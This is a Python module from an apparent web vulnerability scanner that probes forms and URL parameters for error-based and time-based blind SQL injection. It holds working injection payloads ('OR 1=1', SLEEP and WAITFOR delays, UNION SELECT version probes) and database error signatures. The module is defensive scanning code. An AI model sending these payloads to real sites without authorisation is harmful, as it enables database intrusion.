"""
sql_injection.py — SQL Injection scanner (OWASP A03:2021 Injection).

Tests for error-based and time-based blind SQL injection in:
- HTML form fields (POST and GET)
- URL query parameters

Phase 12 (§M.6): after an error-based or time-based candidate the module sends the
bounded UNION SELECT DB-metadata probes and records ONLY the DB engine + version
string (``db_version`` + ``proof = "union_select_metadata"``) — no schema, no table
and no user data. The finding stays ``suspected``; the verification pipeline decides
promotion.
"""
import re
import time
from typing import List, Optional, Tuple
from urllib.parse import urlparse, parse_qs

import requests
from .scanner_base import ScannerBase, fill_form, injectable_inputs

#: UNION SELECT DB-metadata probes (Phase 12 §M.6) — proof-of-exploitability via the
#: DB engine + version string ONLY: no schema dump, no table dump, no user data.
UNION_PROBES = (
    "' UNION SELECT 1,version(),3-- ",
    "' UNION SELECT 1,@@version,3-- ",
    "' UNION SELECT 1,banner,3 FROM v$version-- ",
    "' UNION SELECT 1,sqlite_version(),3-- ",
    "' UNION SELECT 1,version(),3,4-- ",
)

#: Frozen DB version markers: ``(engine, compiled pattern)``; group 1 is the version.
#: Each pattern needs the engine name next to the version (``MySQL 8.0.35`` or the
#: MariaDB banner form ``10.6.12-MariaDB``), so a version elsewhere in the page
#: can never be attributed to an engine.
DB_VERSION_PATTERNS = (
    ("MySQL/MariaDB", re.compile(r"(?i)(\d+\.\d+\.\d+)[-\s]{0,2}\b(?:MySQL|MariaDB)\b")),
    ("MySQL/MariaDB", re.compile(r"(?i)\b(?:MySQL|MariaDB)\b[\s/:-]{1,3}(\d+\.\d+\.\d+)")),
    ("PostgreSQL", re.compile(r"(?i)\bPostgreSQL\b[\s:]{1,2}(\d+(?:\.\d+)+)")),
    ("MSSQL", re.compile(r"(?i)\bMicrosoft SQL Server\b[\s:]{0,2}(\d+(?:\.\d+)*)")),
    ("Oracle", re.compile(r"(?i)\bOracle\b[^\n]{0,60}?(\d+(?:\.\d+)+)")),
    ("SQLite", re.compile(r"(?i)\bSQLite\b[^\n]{0,20}?(\d+\.\d+\.\d+)")),
)


def match_db_version(body: str) -> Optional[Tuple[str, str]]:
    """The first frozen ``(engine, version)`` metadata pair in *body*, or ``None``.

    A match needs the engine name **and** a version string next to it, so a
    reflected UNION payload (which carries neither) can never match.
    """
    if not body:
        return None
    for engine, pattern in DB_VERSION_PATTERNS:
        match = pattern.search(body)
        if match:
            return engine, match.group(1)
    return None


class SQLiScanner(ScannerBase):
    """
    OWASP A03:2021 — Injection (SQL Injection)

    Techniques:
    - Error-based: Inject SQL syntax and look for database error messages in response
    - Time-based blind: Inject SLEEP()/WAITFOR DELAY and measure response time
    """

    # Database error signatures for error-based detection
    ERROR_SIGNATURES = [
        "you have an error in your sql syntax",
        "warning: mysql",
        "unclosed quotation mark after the character string",
        "quoted string not properly terminated",
        "microsoft ole db provider for sql server",
        "odbc microsoft access driver",
        "ora-01756",  # Oracle
        "ora-00933",  # Oracle
        "pg::syntaxerror",  # PostgreSQL
        "psql error",
        "sqlite_error",
        "sqlite error",
        "syntax error in query expression",
        "data type mismatch in criteria expression",
        "[microsoft][odbc",
        "[mysql][odbc",
        "supplied argument is not a valid mysql",
        "mysql_fetch",
    ]
    # Generic strings such as "division by zero", "invalid use of null" and
    # "num_rows" were removed in 2.1.3: they appear in ordinary application
    # errors and produced false positives.

    # Substrings that mark a payload as time-based (run with a timing baseline).
    _TIME_MARKERS = ("sleep(", "waitfor delay", "pg_sleep", "benchmark(", "dbms_pipe.receive_message")
    MAX_PAYLOADS = 12  # per target, error-based

    # Error-based payloads
    ERROR_PAYLOADS = [
        "'",
        "''",
        "' OR '1'='1",
        "' OR 1=1--",
        "' OR 1=1#",
        "\" OR \"1\"=\"1",
        "1' ORDER BY 1--",
        "1' ORDER BY 100--",
        "'; SELECT SLEEP(0)--",
        "1 AND 1=1",
        "1 AND 1=2",
    ]

    # Time-based payloads (look for response time > threshold)
    TIME_PAYLOADS = [
        "' OR SLEEP(5)-- -",
        "1'; WAITFOR DELAY '0:0:5'--",
        "'; SELECT pg_sleep(5)--",
        "1 UNION SELECT SLEEP(5)--",
    ]

    TIME_THRESHOLD = 4.0  # seconds

    def scan(self) -> List[dict]:
        """
        Run SQLi checks. Call this after setting self.forms and self.url_params
        via the orchestrator.
        """
        return self.findings

    def scan_forms(self, forms: List[dict]) -> List[dict]:
        """Test all discovered forms for SQL injection."""
        for form in forms:
            if form.get("method", "GET").upper() == "POST":
                findings = self._test_form_post(form)
            else:
                findings = self._test_form_get(form)
            self.findings.extend(findings)
        return self.findings

    def scan_url_params(self, url_params: List[dict]) -> List[dict]:
        """Test URL query parameters for SQL injection."""
        for param_info in url_params:
            findings = self._test_url_param(param_info)
            self.findings.extend(findings)
        return self.findings

    @classmethod
    def _is_time_payload(cls, payload: str) -> bool:
        low = payload.lower()
        return any(m in low for m in cls._TIME_MARKERS)

    @property
    def _error_payloads(self) -> List[str]:
        pool = self.custom_payloads if self.custom_payloads else self.ERROR_PAYLOADS
        return [p for p in pool if not self._is_time_payload(p)]

    @property
    def _time_payloads(self) -> List[str]:
        # Time-based payloads in a loaded payload list are not sent as plain error
        # probes; they are routed here and measured against a baseline. A custom
        # list without any is respected: no built-in payload is added to it.
        if self.custom_payloads:
            return [p for p in self.custom_payloads if self._is_time_payload(p)]
        return list(self.TIME_PAYLOADS)

    def _timed(self, send) -> tuple:
        """Return (elapsed_seconds, timed_out) for one request."""
        self._pause()
        start = time.monotonic()
        try:
            resp = send()
        except requests.Timeout:
            return time.monotonic() - start, True
        except requests.RequestException:
            return 0.0, False
        # Response.elapsed excludes any wait the rate-limit guard added before
        # the request was sent; wall-clock time would count it as a SQL delay.
        return sum((r.elapsed.total_seconds() for r in [*resp.history, resp]), 0.0), False

    def _time_finding(self, kind: str, url: str, param: str, payload: str,
                      elapsed: float, baseline: float, timed_out: bool) -> dict:
        title = {"form": "SQL Injection (Time-Based Blind) in Form",
                 "param": f"SQL Injection (Time-Based Blind) in URL Parameter '{param}'"}[kind]
        f = self._finding(
            title=title,
            severity="HIGH",
            description=(f"The response took {elapsed:.1f}s after a time-delay payload, against a "
                         f"{baseline:.1f}s baseline for a harmless value in '{param}'. "
                         "This indicates blind SQL injection."),
            evidence=(f"Payload: {payload!r} -> {'timed out' if timed_out else f'{elapsed:.1f}s'} "
                      f"(baseline {baseline:.1f}s)"),
            recommendation="Use parameterized queries / prepared statements for all database queries.",
            owasp_id="A03:2021", url=url, cwe_id="CWE-89", parameter=param, payload=payload,
        )
        f["verification_status"] = "suspected"
        f["verification_reason"] = (
            f"Delay of {elapsed - baseline:.1f}s over a {baseline:.1f}s baseline; "
            "no database error signature captured")
        return f

    def _time_scan(self, url: str, param: str, kind: str, send_for) -> List[dict]:
        """Shared time-based check. ``send_for(value)`` performs one request."""
        payloads = self._time_payloads[: self.MAX_PAYLOADS]
        if not payloads:
            return []
        base_elapsed, base_timeout = self._timed(lambda: send_for("1"))
        if base_timeout:
            return []                       # slow host: a timeout proves nothing
        for payload in payloads:
            elapsed, timed_out = self._timed(lambda p=payload: send_for(p))
            if elapsed - base_elapsed >= self.TIME_THRESHOLD:
                # One slow answer can be network jitter: the delay must repeat,
                # and a harmless value must still be fast.
                again, _ = self._timed(lambda p=payload: send_for(p))
                control, control_timeout = self._timed(lambda: send_for("1"))
                if (again - base_elapsed < self.TIME_THRESHOLD or control_timeout
                        or control - base_elapsed >= self.TIME_THRESHOLD):
                    continue
                finding = self._time_finding(kind, url, param, payload, elapsed,
                                             base_elapsed, timed_out)
                self._apply_union_proof(finding, send_for)
                return [finding]
        return []

    def _apply_union_proof(self, finding: dict, send_for) -> dict:
        """Enrich a candidate SQLi finding with the UNION SELECT DB-metadata proof (§M.6).

        Bounded to the DB engine + version string: no schema is listed, no table is
        dumped and no user data is read. The finding stays ``suspected`` — the existing
        verification pipeline decides promotion. ``send_for(value)`` performs one
        request for a probe against the same parameter/form.
        """
        for payload in UNION_PROBES:
            try:
                resp = send_for(payload)
            except requests.RequestException:
                continue
            self._pause()
            if resp is None or int(getattr(resp, "status_code", 500) or 500) >= 400:
                continue
            matched = match_db_version(getattr(resp, "text", "") or "")
            if matched is None:
                continue
            engine, version = matched
            finding["db_version"] = {"engine": engine, "version": version}
            finding["proof"] = "union_select_metadata"
            self.attach_response_context(finding, resp)
            return finding
        return finding

    def _test_form_post(self, form: dict) -> List[dict]:
        """Test a POST form for SQLi."""
        results = []
        inputs = [i for i in form.get("inputs", []) if i.get("name")]
        targets = injectable_inputs(inputs)
        if not targets:
            return results
        param_names = ", ".join(i["name"] for i in targets)
        action = form["action"]

        def send_for(value: str) -> requests.Response:
            return self.session.post(action, data=fill_form(inputs, value),
                                     timeout=self.TIME_THRESHOLD + 3, allow_redirects=True)

        for payload in self._error_payloads[: self.MAX_PAYLOADS]:
            data = fill_form(inputs, payload)
            try:
                resp = self.session.post(
                    form["action"], data=data, timeout=self.timeout, allow_redirects=True
                )
            except requests.RequestException:
                continue
            self._pause()
            body_lower = resp.text.lower()
            for sig in self.ERROR_SIGNATURES:
                if sig in body_lower:
                    results.append(self._finding(
                        title="SQL Injection (Error-Based) in Form",
                        severity="CRITICAL",
                        description=(
                            f"A SQL error was returned when injecting into form fields: {param_names}. "
                            f"Error-based SQL injection allows attackers to extract database content."
                        ),
                        evidence=f"Payload: {payload!r} → Response contained: '{sig}'",
                        recommendation=(
                            "Use parameterized queries / prepared statements. "
                            "Never concatenate user input into SQL strings."
                        ),
                        owasp_id="A03:2021",
                        url=form["action"],
                        cwe_id="CWE-89",
                        parameter=param_names,
                        payload=payload,
                    ))
                    self.attach_response_context(results[-1], resp, payload)
                    self._apply_union_proof(results[-1], send_for)
                    return results  # One finding per form is enough

        return self._time_scan(action, param_names, "form", send_for)

    def _test_form_get(self, form: dict) -> List[dict]:
        """Test a GET form by appending params to URL."""
        results = []
        inputs = [i for i in form.get("inputs", []) if i.get("name")]
        targets = injectable_inputs(inputs)
        if not targets:
            return results
        param_names = ", ".join(i["name"] for i in targets)
        action = form["action"]

        def send_for(value: str) -> requests.Response:
            return self.session.get(action, params=fill_form(inputs, value),
                                    timeout=self.TIME_THRESHOLD + 3)

        for payload in self._error_payloads[: self.MAX_PAYLOADS]:
            params = fill_form(inputs, payload)
            try:
                resp = self.session.get(
                    form["action"], params=params, timeout=self.timeout
                )
                self._pause()
                body_lower = resp.text.lower()
                for sig in self.ERROR_SIGNATURES:
                    if sig in body_lower:
                        results.append(self.attach_response_context(self._finding(
                            title="SQL Injection (Error-Based) in GET Form",
                            severity="CRITICAL",
                            description="SQL error returned from GET form submission.",
                            evidence=f"Payload: {payload!r} → Response: '{sig}'",
                            recommendation="Use parameterized queries.",
                            owasp_id="A03:2021",
                            url=form["action"],
                            cwe_id="CWE-89",
                            parameter=param_names,
                            payload=payload,
                        ), resp, payload))
                        self._apply_union_proof(results[-1], send_for)
                        return results
            except requests.RequestException:
                continue
        return self._time_scan(action, param_names, "form", send_for)

    def _test_url_param(self, param_info: dict) -> List[dict]:
        """Test a URL parameter for SQLi."""
        results = []
        url = param_info["url"]
        param = param_info["param_name"]
        parsed = urlparse(url)
        params = parse_qs(parsed.query, keep_blank_values=True)
        base = f"{parsed.scheme}://{parsed.netloc}{parsed.path}"

        def send(value):
            q = {k: v[0] for k, v in params.items()}
            q[param] = value
            return self.session.get(base, params=q, timeout=self.TIME_THRESHOLD + 3)

        for payload in self._error_payloads[: self.MAX_PAYLOADS]:
            test_params = dict(params)
            test_params[param] = [payload]
            try:
                resp = self.session.get(
                    f"{parsed.scheme}://{parsed.netloc}{parsed.path}",
                    params={k: v[0] for k, v in test_params.items()},
                    timeout=self.timeout,
                )
                self._pause()
                for sig in self.ERROR_SIGNATURES:
                    if sig in resp.text.lower():
                        results.append(self.attach_response_context(self._finding(
                            title=f"SQL Injection (Error-Based) in URL Parameter '{param}'",
                            severity="CRITICAL",
                            description=f"SQL error returned when injecting into URL parameter '{param}'.",
                            evidence=f"Payload: {payload!r} → Response: '{sig}'",
                            recommendation="Use parameterized queries.",
                            owasp_id="A03:2021",
                            url=url,
                            cwe_id="CWE-89",
                            parameter=param,
                            payload=payload,
                        ), resp, payload))
                        self._apply_union_proof(results[-1], send)
                        return results
            except requests.RequestException:
                continue
        return self._time_scan(url, param, "param", send)
